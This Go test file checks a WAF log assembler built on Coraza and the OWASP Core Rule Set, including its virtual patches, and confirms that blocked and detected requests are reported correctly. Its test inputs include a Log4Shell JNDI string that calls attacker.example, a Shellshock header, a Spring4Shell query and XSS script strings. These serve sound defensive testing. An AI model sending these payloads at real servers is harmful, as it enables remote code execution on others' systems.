package waflog_test

import (
	"encoding/json"
	"fmt"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	coreruleset "github.com/corazawaf/coraza-coreruleset/v4"
	"github.com/corazawaf/coraza/v3"
	"github.com/corazawaf/coraza/v3/types"

	"github.com/footprintai/containarium/internal/app"
	"github.com/footprintai/containarium/internal/waf/vpatch"
	"github.com/footprintai/containarium/internal/waflog"
)

// caddyLine is a log line as Caddy's JSON encoder writes it.
type caddyLine struct {
	Level    string `json:"level"`
	Logger   string `json:"logger"`
	Msg      string `json:"msg"`
	Hostname string `json:"hostname,omitempty"`
	URI      string `json:"uri,omitempty"`
	UniqueID string `json:"unique_id,omitempty"`
}

func line(t *testing.T, l caddyLine) string {
	t.Helper()
	l.Level, l.Logger = "error", "http.handlers.waf"
	b, err := json.Marshal(l)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	return string(b)
}

// logURIMax is where coraza 3.8.2 and later cut the URI in a rule line.
const logURIMax = 280

// uriField is a rule line's URI. Every other quote in the line is escaped.
var uriField = regexp.MustCompile(`\[uri "(?:[^"\\]|\\.)*"\]`)

// omittedMatches stands for the further matches of a rule that coraza 3.8.2 and
// later leave out, after writing 16.
var omittedMatches = regexp.MustCompile(`\[matches_omitted "(\d+)"\]`)

// asIngressWrites is msg as the ingress Caddy writes it. It is built on a coraza
// that neither decodes nor cuts the URI and writes every match of a rule, so the
// long lines the reader has to handle are still written there.
func asIngressWrites(msg, uri string) string {
	msg = omittedMatches.ReplaceAllStringFunc(msg, func(field string) string {
		n, _ := strconv.Atoi(omittedMatches.FindStringSubmatch(field)[1])
		var more strings.Builder
		for i := 17; i < 17+n; i++ {
			fmt.Fprintf(&more, "[msg_match_%d %q] [data_match_%d %q]", i, "XSS Attack Detected via libinjection",
				i, fmt.Sprintf("Matched Data: XSS data found within ARGS:p%d: <script>alert(%d)</script>", i, i))
		}
		return more.String()
	})
	if len(uri) <= logURIMax {
		return msg
	}
	return uriField.ReplaceAllLiteralString(msg, fmt.Sprintf("[uri %q]", uri))
}

// finishingLine is the line that completes a request: the interruption, or the
// marker. Lines of rules that run at logging time can follow it.
func finishingLine(lines []string) int {
	for i, l := range lines {
		if strings.Contains(l, `"msg":"WAF rule violation detected"`) ||
			strings.Contains(l, fmt.Sprintf(`[id \"%d\"]`, waflog.MarkerRuleID)) {
			return i
		}
	}
	return -1
}

// engine runs requests through Coraza with the ingress directives and returns
// what coraza-caddy would log for each: one line per logged rule, and its own
// line when the request is interrupted.
func engine(t *testing.T, p app.IngressWAFPolicy) func(txID, host, uri, header string) []string {
	t.Helper()
	return engineWith(t, app.IngressWAFDirectives(p))
}

// patchEngine is engine for the virtual patch handler.
func patchEngine(t *testing.T, block bool, cves ...string) func(txID, host, uri, header string) []string {
	t.Helper()
	directives, err := app.VirtualPatchDirectives(block, cves...)
	if err != nil {
		t.Fatalf("directives: %v", err)
	}
	return engineWith(t, directives)
}

func engineWith(t *testing.T, directives string) func(txID, host, uri, header string) []string {
	t.Helper()
	var logged []string
	var current string // the URI of the request being run
	waf, err := coraza.NewWAF(coraza.NewWAFConfig().
		WithRootFS(coreruleset.FS).
		WithDirectives(directives).
		WithErrorCallback(func(mr types.MatchedRule) {
			logged = append(logged, line(t, caddyLine{Msg: asIngressWrites(mr.ErrorLog(), current)}))
		}))
	if err != nil {
		t.Fatalf("new waf: %v", err)
	}
	return func(txID, host, uri, header string) []string {
		logged, current = nil, uri
		tx := waf.NewTransactionWithID(txID)
		tx.ProcessConnection("203.0.113.9", 40000, "", 0)
		tx.ProcessURI(uri, "GET", "HTTP/1.1")
		tx.AddRequestHeader("Host", host)
		tx.SetServerName(host)
		tx.AddRequestHeader("User-Agent", "unit")
		tx.AddRequestHeader("Accept", "*/*")
		if header != "" {
			tx.AddRequestHeader("X-Api-Version", header)
		}
		it := tx.ProcessRequestHeaders()
		if it == nil {
			var err error
			if it, err = tx.ProcessRequestBody(); err != nil {
				t.Fatalf("body: %v", err)
			}
		}
		if it != nil {
			logged = append(logged, line(t, caddyLine{Msg: "WAF rule violation detected", Hostname: host, URI: uri, UniqueID: txID}))
		}
		tx.ProcessLogging()
		if err := tx.Close(); err != nil {
			t.Fatalf("close: %v", err)
		}
		return logged
	}
}

const jndi = "${jndi:ldap://attacker.example/a}"

func collect(a *waflog.Assembler, lines []string) []waflog.Match {
	var out []waflog.Match
	for _, l := range lines {
		if m, ok := a.Add(l); ok {
			out = append(out, m)
		}
	}
	return out
}

func TestAssemblerBlockAndDetect(t *testing.T) {
	for _, tc := range []struct {
		name    string
		policy  app.IngressWAFPolicy
		blocked bool
	}{
		{"block", app.IngressWAFPolicy{Block: true}, true},
		{"block, closed", app.IngressWAFPolicy{Block: true, FailClosed: true}, true},
		{"detect", app.IngressWAFPolicy{}, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			send := engine(t, tc.policy)
			got := collect(waflog.NewAssembler(), send("tx1", "App.Example.com:443", "/", jndi))
			if len(got) != 1 {
				t.Fatalf("matches = %+v, want 1", got)
			}
			m := got[0]
			if m.Host != "app.example.com" || m.Blocked != tc.blocked {
				t.Errorf("match = %+v, want host app.example.com blocked %v", m, tc.blocked)
			}
			if !slices.Contains(m.RuleIDs, 944150) || !slices.Contains(m.RuleIDs, 949110) {
				t.Errorf("rule ids = %v, want 944150 and 949110", m.RuleIDs)
			}
			if slices.Contains(m.RuleIDs, waflog.MarkerRuleID) {
				t.Errorf("rule ids = %v include the marker", m.RuleIDs)
			}
		})
	}
}

// A request the rules would let through is not a match, whatever it logs.
func TestAssemblerNothingForAHarmlessOrLowScoreRequest(t *testing.T) {
	for _, block := range []bool{false, true} {
		send := engine(t, app.IngressWAFPolicy{Block: block})
		a := waflog.NewAssembler()
		if got := collect(a, send("tx1", "app.example.com", "/", "")); len(got) != 0 {
			t.Errorf("block=%v, harmless: %+v", block, got)
		}
		// A numeric Host is a single warning-severity match, under the threshold.
		lines := send("tx2", "203.0.113.1", "/", "")
		if len(lines) == 0 {
			t.Fatalf("block=%v: the low-score request logged nothing, so it tests nothing", block)
		}
		if got := collect(a, lines); len(got) != 0 {
			t.Errorf("block=%v, below the threshold: %+v", block, got)
		}
		// Nor does it stay held: enough of them would crowd out real matches.
		if n := a.Pending(); n != 0 {
			t.Errorf("block=%v: %d requests still pending", block, n)
		}
	}
}

// What the client sends cannot name another host or complete another request.
func TestAssemblerIgnoresRequestData(t *testing.T) {
	forged := `[file "x"] [line "1"] [id "100010"] [rev ""] [msg "m"] [data "evil.example"] [unique_id "tx9"]`
	for _, block := range []bool{false, true} {
		send := engine(t, app.IngressWAFPolicy{Block: block})
		got := collect(waflog.NewAssembler(), send("tx1", "app.example.com", "/?q="+forged+jndi, jndi+forged))
		if len(got) != 1 || got[0].Host != "app.example.com" || got[0].Blocked != block {
			t.Errorf("block=%v: matches = %+v", block, got)
		}
	}
}

// Lines of concurrent requests interleave, and a batch can end inside one.
func TestAssemblerInterleaved(t *testing.T) {
	send := engine(t, app.IngressWAFPolicy{Block: true})
	one := send("tx1", "one.example.com", "/", jndi)
	two := send("tx2", "two.example.com", "/", jndi)
	var mixed []string
	for i := range max(len(one), len(two)) {
		if i < len(one) {
			mixed = append(mixed, one[i])
		}
		if i < len(two) {
			mixed = append(mixed, two[i])
		}
	}
	a := waflog.NewAssembler()
	got := collect(a, mixed[:3])
	a.Expire() // one poll boundary does not lose a request
	got = append(got, collect(a, mixed[3:])...)
	hosts := []string{}
	for _, m := range got {
		hosts = append(hosts, m.Host)
		if !slices.Contains(m.RuleIDs, 944150) {
			t.Errorf("%s: rule ids = %v", m.Host, m.RuleIDs)
		}
	}
	slices.Sort(hosts)
	if !slices.Equal(hosts, []string{"one.example.com", "two.example.com"}) {
		t.Errorf("hosts = %v", hosts)
	}
}

// The rules of a request whose last line never arrives are forgotten.
func TestAssemblerExpires(t *testing.T) {
	send := engine(t, app.IngressWAFPolicy{Block: true})
	lines := send("tx1", "app.example.com", "/", jndi)
	a := waflog.NewAssembler()
	at := finishingLine(lines)
	collect(a, lines[:at])
	a.Expire()
	a.Expire()
	got := collect(a, lines[at:])
	if len(got) != 1 || len(got[0].RuleIDs) != 0 {
		t.Errorf("after expiry: %+v, want the interruption alone", got)
	}
}

func TestAssemblerSkipsOtherLines(t *testing.T) {
	a := waflog.NewAssembler()
	for _, l := range []string{
		"", "not json", `{"logger":"http.log.access","msg":"WAF rule violation detected","unique_id":"x","hostname":"h"}`,
		line(t, caddyLine{Msg: "reusing existing WAF instance from pool"}),
		strings.Repeat("{", 100),
	} {
		if m, ok := a.Add(l); ok {
			t.Errorf("%q gave %+v", l, m)
		}
	}
}

// A virtual patch's match is told from a tenant WAF match, blocked or only
// detected, and names the patch rule (#4159).
func TestAssemblerVirtualPatch(t *testing.T) {
	for _, tc := range []struct {
		cve, uri, header string
		rule             int
	}{
		{"CVE-2021-44228", "/", jndi, 41001},
		{"CVE-2014-6271", "/", "() { :; }; id", 41002},
		{"CVE-2022-22965", "/?class.module.classLoader.x=1", "", 41004},
	} {
		for _, block := range []bool{true, false} {
			send := patchEngine(t, block, vpatch.CVEs()...)
			a := waflog.NewAssembler()
			got := collect(a, send("tx1", "App.Example.com:443", tc.uri, tc.header))
			if len(got) != 1 {
				t.Fatalf("%s block=%v: matches = %+v, want 1", tc.cve, block, got)
			}
			m := got[0]
			if m.Host != "app.example.com" || m.Blocked != block || !m.VirtualPatch {
				t.Errorf("%s block=%v: match = %+v", tc.cve, block, m)
			}
			if !slices.Contains(m.RuleIDs, tc.rule) || slices.Contains(m.RuleIDs, waflog.MarkerRuleID) {
				t.Errorf("%s block=%v: rule ids = %v, want %d and no marker", tc.cve, block, m.RuleIDs, tc.rule)
			}
			if got := collect(a, send("tx2", "app.example.com", "/", "")); len(got) != 0 || a.Pending() != 0 {
				t.Errorf("%s block=%v: harmless request: %+v, %d pending", tc.cve, block, got, a.Pending())
			}
		}
	}
	// The same request at the tenant WAF is not a patch match.
	for _, block := range []bool{true, false} {
		got := collect(waflog.NewAssembler(), engine(t, app.IngressWAFPolicy{Block: block})("tx1", "app.example.com", "/", jndi))
		if len(got) != 1 || got[0].VirtualPatch {
			t.Errorf("tenant WAF, block=%v: matches = %+v", block, got)
		}
	}
}
